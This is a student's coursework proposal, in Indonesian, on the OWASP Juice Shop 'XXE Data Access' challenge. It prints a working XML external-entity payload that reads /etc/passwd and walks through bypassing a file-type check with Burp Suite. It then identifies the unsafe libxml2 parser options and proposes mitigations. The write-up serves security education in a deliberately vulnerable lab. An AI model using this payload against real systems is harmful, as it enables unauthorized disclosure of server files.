# Proposal Deep Dive — Rafael Deven Ang (245150200111024)

| Item | Isi |
|---|---|
| Challenge | XXE Data Access (`xxeFileDisclosureChallenge`) |
| Kategori Juice Shop | Security Misconfiguration |
| OWASP Top 10:2021 | A05 — Primary  |
| Tingkat | ★3 |
| Danger Zone | ya (bila ya: dijalankan dengan NODE_ENV=unsafe) |
| Tautan konfirmasi | <tautan komentar di Issue kelas> |

## Catatan awal
xxe data acces adalah kerentanan dimana data di server dapat terjadi leak ketika bad actor berhasil mengupload payload xml. kerentanan ini fokus pada xml parsing yang kurang aman secara konfigurasi default ,dan perlu diberi guardrails.

## Reproduksi eksploit
1. Siapkan burpsuite browser dan buka halaman complain
2. Buat payload xml yang berisi akses ke file:///etc/passwd, yaitu — payload: 


    ```xml
    <?xml version="1.0" encoding="UTF-8"?>
    <!DOCTYPE foo [
    <!ELEMENT foo ANY >
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
    ]>
    <trades>
    <metadata>
        <trader>
        <foo>&xxe;</foo>
        <!-- ds-245150200111024 -->
        </trader>
    </metadata>
    </trades>
    ```
3. namakan payload.xml.zip
4. upload xml.zip sebagai file complaint

bukti : 'bukti/burp-suite-upload.png'

![burp suite download](bukti/burp-suite-upload.png)



5. nyalakan interupt dari burp suite

6. edit http message, ubah nama agar berakhir dengan .xml, hapus bagian extension .zip.

bukti : 'bukti/burp-suite-tamper.png' 

![burp suite tamper payload.xml.zip to payload.xml](bukti/burp-suite-tamper.png)


7. forward di burp suite
bukti (dengan jam) : bukti/burp-suite-http-payload-and-result.png

![alt text](bukti/burp-suite-http-payload-and-result.png)


8. curl untuk membuktikan keberhasilan


hasil curl :

```bash
crimson@Crimson:/mnt/c/Users/rafae$  curl -s "http://localhost:3000/api/Challenges/?key=xxeFileDisclosureChallenge" | grep -o '"solved":[a-z]*'
"solved":true
```

![alt text](bukti/curl-cummand-and-result.png)


## Dugaan lokasi kode
- `app\lib\xml.ts:35, app\lib\xml.ts:21` — parseXmlString/fileUpload, karena di line tersebut file xml di handle dengan configurasi libxml2.ParseOption.XML_PARSE_NOENT dan libxml2.ParseOption.XML_PARSE_DTDLOAD , yang menyebabkan external entity dapat di load , dan dapat di substitusi ke dalam response. selain itu xml parser juga dibuka aksesnya pada line 21, sehingga dapat melakukan load external entity dari file lokal.ditrace berdasarkan kata kunci xxeFileDisclosureChallenge menggunakan fitur search di vscode, sampai ke file fileupload.ts, yang menggunakan method dari xml.ts.



## Rencana deep dive (CB2)
- Pertanyaan yang ingin dijawab: <mis. mengapa filter X bisa dilewati?>

hal ini karena xml langung parse input user yang tidak di sanitasi , dimana juga config xml parser diperbolehkan untuk Entity Resulution , dimana bisa mengambil file:///etc/passwd , ketika xml meminta di <!ENTITY xxe SYSTEM "file:///etc/passwd">. pesan error juga dikembalikan ke user dalam bentuk xmlstring dalam http response, ini juga menjadi jembatan attacker mendapatkan informasi tadi. 

oleh karena itu kita perlu mematikan fitur Entity Resolution, dan melakukan validasi tipe file di back end, agar user tidak dapat melakukan upload file xml dengan front end tampering. juga melakukan abstraksi pesan error agar end user tidak dapat menetahui detail error, sebagai bentuk security through obscurity.

---
Dikerjakan oleh Rafael Deven Ang (245150200111024) — WM ds-245150200111024